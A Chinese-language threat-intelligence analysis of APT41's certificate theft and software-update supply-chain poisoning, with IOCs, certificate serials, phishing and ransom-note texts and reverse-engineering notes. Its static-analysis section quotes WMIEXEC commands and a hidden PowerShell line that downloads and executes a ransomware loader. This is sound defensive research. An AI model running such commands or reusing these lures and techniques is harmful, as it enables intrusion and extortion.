# [APT] APT41（Winnti）窃取签名证书与官方软件更新供应链投毒

* **攻击类型**：国家级 APT 兼商业逐利双重行动（合法代码签名证书窃取与滥用 + 官方软件/游戏更新供应链投毒 + 硬件指纹定向激活 + 鱼叉钓鱼与 AD 域控横向勒索）
* **活跃时间与地区**：2012 年起活跃于游戏产业定向窃利，2014 年起并行开展情报窃密；供应链投毒高发于 2014 年 12 月、2017 年 3–7 月（NetSarang / ShadowPad）、2018 年 6–11 月（ASUS Live Update / ShadowHammer、PointBlank 等）；2020 年 5 月涉及台湾地区能源企业 ColdLock 勒索事件，2020 年 9 月 16 日美国司法部起诉 5 名关联人员（涉全球超 100 家机构，2 名马来西亚涉案人员被捕）；2026 年 4 月 25 日在野捕获最新武器化 `.msi` 实样 · 波及全球至少 14 个国家及香港地区（含美国、法国、英国、德国/瑞士、意大利、荷兰、日本、韩国、印度、新加坡、泰国、缅甸、南非、土耳其等），涵盖软件、游戏、医疗/制药、半导体与高新制造、电信、能源、教育、旅游、媒体与零售行业 · 定量规模：滥用合法数字签名证书至少 19 张（Table 14 明确列明 17 张商业证书序列号及颁发实体）；NetSarang 投毒波及 13 个国家数百家企业；ASUS ShadowHammer 被超 50,000 台终端下载安装，但仅对约 600 个预设 MAC 地址列表中的高价值目标激活二阶段载荷；2012–2018 年某单次游戏产业入侵在不到 3 小时内非法增发数千万美元等值虚拟游戏币并划转至 1,000 余个账户；单轮持续约一年的专项行动攻陷数百家系统并动用近 150 个独立恶意载荷
* **涉事软件与样本**：
  * **被投毒正规软件与游戏分发载体**：NetSarang 官方服务器管理软件更新包（2017-07，ShadowPad / `POISONPLUG.SHADOW`，DLL 加载器 MD5：`97363d50a279492fda14cbab53429e75`）、ASUS Live Update 官方更新工具（2018-06 至 2018-11，ShadowHammer / `DAYJOB`，MD5：`0f49621b06f2cdaac8850c6e9581a594`；二阶段 `POISONPLUG` MD5：`37e100dd8b2ad8b301b130c2bca3f1ea`）、东南亚网游平台及游戏安装器（2014-12 注入 `SOGU`：*Path of Exile* MD5 `72499e9734ea73e1593cf75c3b26cef0`、*League of Legends* MD5 `645925ca66990f8504d9632f7c7b3ae6`、*FIFA Online 3* MD5 `1b135f38c68cab15ef47dfbcbb7ab7b9`；2018-07 注入 `CRACKSHOT`：*Infestation* MD5 `fcfab508663d9ce519b51f767e902806`、*PointBlank* MD5 `0b2e07205245697a749e422238f9f785` 等）；另有同手法关联的 CCleaner 更新包（2017-03，530+ 万/227 万下载量，`DIRTCLEANER` → `COLDJAVA` MD5 `748aa5fcfa2af451c76039faf6a8684d` → `BLACKCOFFEE`）
  * **滥用/被盗合法代码签名证书（Mandiant 披露清单）**：
    * `NetSarang Computer`（序列号 `53:0c:e1:4c:81:f3:62:10:a1:68:2a:ff:17:9e:25:80`，已吊销）
    * `YNK JAPAN Inc`（`67:24:34:0d:db:c7:25:2f:7f:b7:14:b8:12:a5:c0:4d`，VeriSign 签发，已吊销）
    * `Mgame Corp`（`01:00:00:00:00:01:30:73:85:f7:02`，已过期）、`Neowiz CORPORATION`（`5c:2f:97:a3:1a:bc:32:b0:8c:ac:01:00:59:8f:32:f6`）、`Webzen Inc.`（`18:63:79:57:5a:31:46:e2:6b:ef:c9:0a:58:0d:1b:d2`）、`Shanda Games`（`30:d3:c1:67:26:5b:52:0c:b8:7f:25:84:4f:95:cb:04`）、`XL Games Co.`（`7b:d5:58:18:c5:97:1b:63:dc:45:cf:57:cb:eb:95:0b` / `xlgames` `63:66:a9:ac:97:df:4d:e1:73:66:94:3c:9b:29:1a:aa`）、`Wemade Entertainment co.`（`47:6b:f2:4a:4b:1e:9f:4b:c2:a6:1b:15:21:15:e1:fe`）、`Zepetto Co.`（`fd:f2:83:7d:ac:12:b7:bb:30:ad:05:8f:99:9e:cf:00`）、`Electronics Extreme Limited`（`25:f8:78:22:de:56:d3:98:21:59:28:73:ea:09:ca:37`）、`GameUS Inc`（`54:c6:c1:40:6f:b4:ac:b5:d2:06:74:e9:93:92:c6:3e`）、`En Masse Entertainment`（`1e:52:bb:f5:c9:0e:c1:64:d0:5b:e0:e4:16:61:52:5f`）、`Guangzhou YuanLuo Technology Co.`（2 枚）、`Fuqing Dawu Technology Co.`、`Nanjing Ranyi Technology Co.`；另有伪造自签名 `Microsoft Certificate Authority` 证书（`(Negative)77:62:e5:c6:c9:c2:75:59:b0:b8:f5:56:60:61:d8:78`）
  * **主要恶意家族与本地实样**：`POISONPLUG` / `POISONPLUG.SHADOW`（ShadowPad）、`HIGHNOON`（Winnti / `HIGHNOON.BIN` / `HIGHNOON.LITE` / `HIGHNOON.LINUX`）、`SOGU`（PlugX）、`PHOTO`（Derusbi）、`CRACKSHOT`、`CROSSWALK`、`GEARSHIFT`、`ROCKBOOT`（MBR Bootkit）、`ADORE.XSEC` / `Adore-NG`（Linux Rootkit）、`ColdLock`（勒索软件，加载器 `lc.tmp`）、`Encryptor RaaS`；**本地归档最新实样**：`luomaÕôìÕ¦ö.msi`（`4,177,920` 字节 OLE2 MSI 安装包，魔数 `0xd0cf11e0`，SHA-256：`1b3577d4ef4e553995842f1feae47df6fce2a1e77893dbea2ce5a5135f248507`，2026-04-25 捕获，标注 `apt, APT41, CHN, msi, QuasarRAT`）
  * **仿冒域名、DDR 与 C2**：反病毒仿冒域名 `kasparsky[.]net`、`macfee[.]ga`、`symanteclabs[.]com`；游戏反作弊仿冒 C2 `xigncodeservice[.]com`、`gxxservice[.]com`、`infestexe[.]com`、`gs4.playdr2[.]tw`；传统 C2 `notped[.]com`、`dnsgogle[.]com`、`operatingbox[.]com`、`sexyjapan.ddns[.]info`、`104[.]233[.]224[.]227`；死信箱解析（DDR）滥用 Google Docs 文档（`https://docs.google.com/document/d/1iQwnF3ibWPZ6-95VHrRAPrL6u_UT_K7X-rQrB7xt95k` 等）与 Steam 社区主页（`https://steamcommunity.com/id/oswal053`、`119887132`、`869406565`）、GitHub、Pastebin
  * **高危机制与白加黑载体**：合法签名的 DLL 侧载宿主程序 `nvSmartEx.exe`（MD5：`09b8b54f78a10c435cd319070aa13c28`）、`form.exe`（MD5：`26a196afc8e6aff6fc6c46734bf228cb`）；AD 域组策略（GPO）下发计划任务、MBR 引导区篡改（绕过内核驱动强制签名校验）、TeamViewer 远程会话投递、CVE-2019-3396（Confluence，披露后 23 天即在野利用）/ CVE-2017-11882 / CVE-2017-0199 等漏洞

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：入侵上游开发商构建环境窃取签名证书，或实施热点/冒名鱼叉投递

* **行为序列与强迫交互**：
  1. **上游渗透与证书窃取路线**：APT41 自 2012 年起多次利用窃取的 VPN 凭据、TeamViewer 远程协助会话（如 2017 年 7 月与 2018 年 5 月医疗企业入侵）或公开漏洞（如 CVE-2019-3396），直接攻入游戏工作室（Mgame、Neowiz、Webzen、NetSarang 等）及软件厂商的研发与构建（Build）生产环境，盗取至少 19 张有效代码签名证书私钥，或将恶意代码直接注入待编译的官方工程源码中。
  2. **外部鱼叉钓鱼投递路线**：针对特定新闻媒体、加密货币交易所或企业员工，APT41 冒充真实行业人物或利用时事恐慌制作高相关性诱饵附件（`.chm`、`.7z`、`FairWin.chm`、`luoma...msi` 等）：
     * **2015 年（日本媒体机构）**：投递以中东呼吸综合征防疫为主题的恶意文档（MD5：`5e87b09f9a3f1b728c9797560a38764b`）。
     * **2016 年 8 月（台湾地区报社）**：使用邮箱 `hrsimon59@gmail.com` 发送主题为 `"I have a little surprise for you :)"` 的邮件，附带 `Documents.7z`（MD5：`8c6cceae2eea92deb6f7632f949293f0`）。
     * **2018 年 6 月（欧洲比特币交易所/加密平台）**：沿用同一发件身份，并盗用美国游戏公司 Valve 员工 `"Tom Giardino"` 的姓名，向目标发送邀请加入所谓“区块链去中心化游戏平台 FairWin”的钓鱼邮件，附件为武器化的 `FairWin.chm`（MD5：`223e4cc4cf5ce049f300671697a17a01`）。
     * **2026 年 4 月（政务/通信/科技目标）**：以含东亚多字节字符名称的武器化安装包 `luomaÕôìÕ¦ö.msi`（4.17 MB）伪装常规软件安装包诱导运维与办公人员双击运行。
* **真实诱骗原话 / 界面文案**：

> **【2015 年日本媒体诱饵文档标题】**
> * `"中東呼吸器症候群(MERS)の予防"`（中东呼吸综合征（MERS）的预防）
>
> **【2016 年台湾媒体钓鱼邮件主题】**
> * `"I have a little surprise for you :)"`（我给你准备了一个小惊喜 :)）
>
> **【2017 年 10 月香港媒体钓鱼邮件主题】**
> * `"help"`（求助）
>
> **【2018 年 6 月冒充 Valve 员工的 FairWin 加密游戏平台钓鱼邮件原文】**
> * 主题：`"项目 (FairWin) 上线申请!"` / `"Project (FairWin) online application!"`
> * 正文：`"Project Introduction: FairWin is a decentralized online gaming platform. Be sure to win fairness because our special FairChannel guarantees accurate RTP rates. The system is based on a blockchain, which means that the gameplay process is open. The payment of the bonus is automatic. Not dependent on the organizer. In addition to this, we also offer fun generous games with fascinating graphics. It can be run on any device and any browser so that all players can enjoy these experiences. Please refer to the attachment for other details!"`（项目介绍：FairWin 是一个去中心化在线游戏平台。由于我们特有的 FairChannel 确保了精准的返奖率，您可以放心赢取公平奖励。该系统基于区块链，意味着游戏过程公开透明，奖金自动支付、不依赖组织方……详情请参阅附件！）

#### 阶段 2：借官方软件更新通道与有效合法数字签名分发木马化更新包

* **行为序列与强迫交互**：
  1. **官方更新通道投毒（NetSarang / ShadowPad，2017 年 7 月）**：APT41 将一阶段 `POISONPLUG.SHADOW` 恶意 DLL 加载器注入全球数百家企业使用的 NetSarang 官方服务器管理软件更新包，并使用合法有效的 `NetSarang Computer` 代码签名证书（2016-10-13 签发）签署。终端用户通过正常软件自动更新机制下载安装，毫无异常提示即被植入后门，波及 13 个国家。
  2. **硬件厂商更新工具投毒（ASUS Live Update / ShadowHammer，2018 年 6–11 月）**：官方合法签名的 ASUS 电脑更新程序被替换为木马化版本（`DAYJOB`），全球超过 50,000 台终端通过官方渠道自动下载并安装该更新。
  3. **游戏安装器与反作弊命名仿冒（2014 年 12 月、2018 年 7 月）**：替换东南亚游戏发行商托管的 *Path of Exile*、*League of Legends*、*FIFA Online 3*、*Infestation* 与 *PointBlank* 官方客户端安装包，捆绑 `SOGU` 或 `CRACKSHOT` 后门并用被盗游戏公司证书签名；其中 *PointBlank* 行动甚至注册仿冒知名游戏反作弊服务 Xigncode 的域名 `xigncodeservice[.]com` 作为 C2 以迷惑安全审查。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段新增弹窗文字（利用官方更新器与正规游戏安装包本身的品牌信任及合法数字签名自动通过系统与杀软校验）。

#### 阶段 3：目标指纹白名单筛选、白加黑侧载与域控 GPO 静默展开

* **行为序列与强迫交互**：
  1. **精准白名单激活（防广谱暴露）**：在 ShadowHammer 行动中，虽然超过 50,000 台终端安装了被投毒的更新包，但一阶段载荷仅比对本机无线网卡等硬件 MAC 地址列表（约 600 个预设目标，含电信企业设备），仅对命中目标下载二阶段 `POISONPLUG`；部分 `POISONPLUG` 样本进一步校验 `C:\` 盘卷序列号（如 `0xc25cff4c`）才允许运行。在 ShadowPad 行动中，二阶段 Shellcode 必须通过一阶段 DGA DNS 通信获取特定解密密钥后才会激活。
  2. **合法签名程序 DLL 侧载与死信箱通信**：利用 NVIDIA 等合法签名程序（如 `nvSmartEx.exe`、`form.exe`）侧载恶意 DLL，并将加密 C2 指令隐藏在 Google Docs 文档或 Valve Steam 社区个人主页中（Dead Drop Resolvers），使外联流量混入正常云办公与游戏社区访问。
  3. **域控权限接管与 GPO 批量部署（ColdLock 勒索事件，2020 年 5 月台湾地区能源企业）**：攻击者在目标内网长期潜伏（先以自定义 Windows 服务加载器释放 Cobalt Strike Beacon，使用 `NTDSDump`、`Mimikatz`、`WCE` 导出域凭据），获取总部 Active Directory（AD）域控制器账号密码后，直接篡改域组策略对象（GPO），为所有域成员下发“计划任务（Scheduled Task）”，强制分支域控及全部服务器、桌面/笔记本终端通过 SMB（`\\HQSDC1\netlogon\lc.tmp`）及内部 IIS Web 服务拉取 `lc.tmp` 加载器并由隐藏窗口的 PowerShell 执行。

![阶段 3 实景（报告原图）：APT41 入侵总部域控制器并篡改 GPO 批量下发计划任务向分支域控与全网终端分发勒索载荷的攻击架构图](../assets/report_screenshots/p5_apt/www-trendmicro-com-be49ca0b1e_5e85dcdd.png)

![阶段 3 实景（报告原图）：群组原则管理编辑器中被攻击者篡改的 GPO 排定工作动作配置，通过 PowerShell 隐藏窗口拉取并执行 lc.tmp 载荷](../assets/report_screenshots/p5_apt/www-trendmicro-com-be49ca0b1e_89d89c44.png)

* **真实诱骗原话 / 界面文案**：原文未披露本阶段面对终端用户的欺骗性文案（依赖隐藏窗口 `powershell -w hidden -nop` 与系统计划任务静默执行）。

#### 阶段 4：双重目的收割——商业情报窃密、游戏虚拟货币刷取与勒索敲诈

* **行为序列与强迫交互**：
  1. **商业情报与 PII 窃取（工作日白班时段为主）**：针对医疗器械、生物制药（如 2014–2016 年并发攻击某医疗器械子公司及其并购中的生物技术企业，利用 `GEARSHIFT` 键盘记录器并窃取对方数字证书用于签署下一轮攻击载荷）、电信（窃取通话记录）、高校及零售并购谈判机密，将目标数据打包为 RAR 压缩包经隐蔽通道外传。
  2. **游戏虚拟货币欺诈与挖矿（夜间兼职时段 18:00–07:00 UTC+8 为主）**：利用在游戏生产环境与数据库获取的控制权，在不足 3 小时内向超过 1,000 个账户生成价值数千万美元的虚拟游戏币并经地下黑市洗白变现；或在受害主机部署 `XMRig` 门罗币挖矿程序。
  3. **DNS 劫持阻断杀软与勒索收割**：当无法从游戏内经济系统变现或针对能源/非营利机构实施破坏时，APT41 先通过 DNS 管理控制台将杀毒软件更新域名转发至 `1.1.1.1` 阻断特征库升级，再通过 GPO 下发 `ColdLock`（加密数据库与邮件服务器）或购买的 Tor 暗网 `Encryptor RaaS`（抽成 20%）勒索软件并弹出双语勒索提示。
* **真实诱骗原话 / 界面文案**：

> **【Encryptor RaaS 勒索信原文（Mandiant 报告 Figure 7）】**
> * `"ATTENTION! The files on your computer have been securely encrypted. To get access to your files again, follow the instructions at:"`（注意！您计算机上的文件已被安全加密。要重新访问您的文件，请按照以下地址的指示操作：）
> * `"ACHTUNG! Die Dateien auf Ihrem Computer wurden ischer verschluesselt. Um den Zugriff auf Ihre Dateien wiederzuerlangen, folgen Sie der Anleitung auf:"`（德文警告：您计算机上的文件已被安全加密，请按指引恢复访问。）

---

### 真实样本静态逆向与代码对抗特征

* **`POISONPLUG` / `POISONPLUG.SHADOW` 共享 API 哈希与死信箱解析（Mandiant 逆向）**：
  * `POISONPLUG` 一阶段加载器（MD5：`830a09ff05eac9a5f42897ba5176a36a`）与 NetSarang `POISONPLUG.SHADOW`（MD5：`a6c7db170bc7a4ee2cdb192247b59cd6`）在入口点后均存在长度 `0x60` 字节的相同结构化数据区，并采用完全一致的自定义 API 哈希算法（逐字节右旋 8 位 `ror 8`、`or 0x20` 后与 4 字节密钥 `0x7C35D9A3` 异或；据此算出 `kernel32.dll` 哈希为 `0xFD5B1261`）：
    ```asm
    seg000:00010246  movzx   edi, byte ptr [eax]
    seg000:00010249  ror     esi, 8
    seg000:0001024C  or      edi, 20h
    seg000:0001024F  add     esi, edi
    seg000:00010251  add     eax, 2
    seg000:00010254  xor     esi, 7C35D9A3h
    seg000:0001025A  cmp     [eax], dx
    seg000:0001025D  jnz     short loc_10246
    seg000:0001025F  cmp     esi, 0FD5B1261h
    ```
  * 插件架构一致：核心插件 ID 均为 `100`–`104`、`201`（`Plugins`、`Online`、`Config`、`Install`、`HTTP`），通信插件对应 `200/TCP`、`201/HTTP`、`202/UDP`、`203/DNS`、`204/HTTPS`、`205/SSL`，通过检索 `"$"` 分隔符解码响应，或在 Google Docs / Steam 网页中解析标记位。
* **内核持久化和隐藏对抗（Mandiant 披露）**：
  * **Windows MBR Bootkit (`ROCKBOOT`)**：使用被盗 `Mgame` / `Neowiz` 证书签名，直接执行原始磁盘读写篡改 MBR，抢在操作系统内核初始化前接管控制权以持久化 `PHOTO` 与 `TERA` 后门。
  * **Linux Rootkit (`Adore-NG` + `ADORE.XSEC`)**：在 `/etc/rc.d/init.d` 植入隐藏启动脚本，在老旧游戏服务器上隐藏 `ADORE.XSEC` 后门并要求口令鉴权接入。
  * **PDB 调试路径与编译特征**：部分 `HIGHNOON.BIN` 样本保留中文 PDB 路径（如 `D:\桌面\木马\Anti_winmm\AppInit\AppInit\Release\AppInit.pdb`、`H:\RBDoor\Anti_winmm\AppInit\AppInit\Release\AppInit.pdb`），早期 `.chm` 诱饵语言代码被设为 `Chinese (Simplified)`。
* **域内横向与 GPO 载荷投递命令（Trend Micro 截图实证）**：
  * WMIEXEC 横向执行示例：`cmd.exe /c whoami > C:\wmi.dll 2>&1`、`cmd.exe /c a.bat > C:\wmi.dll 2>&1`
  * GPO 计划任务投递 `ColdLock`：`powershell -w hidden -nop - ... IEX (New-Object Net.WebClient).DownloadString('http://<internal_iis>/lc.tmp')`（配合 `\\HQSDC1\netlogon\lc.tmp` SMB 分发）。
* **2026-04 本地实测 `luomaÕôìÕ¦ö.msi` 实样结构锚点**：
  * 文件体积 `4,177,920` 字节，OLE2 复合文档魔数 `0xd0cf11e0`，封装为标准 Windows Installer（`.msi`）不透明二进制容器，表面以东亚多字节字符命名混淆，用于投递后门载荷。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [APT41, A Dual Espionage and Cyber Crime Operation - Mandiant (PDF)](https://services.google.com/fh/files/misc/apt41-a-dual-espionage-and-cyber-crime-operation.pdf)
  * [U.S. Justice Department Charges APT41 Hackers over Global Cyberattacks - Trend Micro](https://www.trendmicro.com/en/research/20/i/u-s--justice-department-charges-apt41-hackers-over-global-cyberattacks.html)
* **真实下载样本**：
  * **APT41（Winnti）武器化安装包 `luomaÕôìÕ¦ö.msi`**：SHA-256：`1b3577d4ef4e553995842f1feae47df6fce2a1e77893dbea2ce5a5135f248507`（MalwareBazaar 来源池标签：`apt, APT41, CHN, msi, QuasarRAT`） | 本地归档路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT41-Winnti-MSI_1b3577d4ef4e_1b3577d4ef4e553995842f1feae47df6fce2a1e77893dbea2ce5a5135f248507.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT41-Winnti-MSI_1b3577d4ef4e5539.msi`
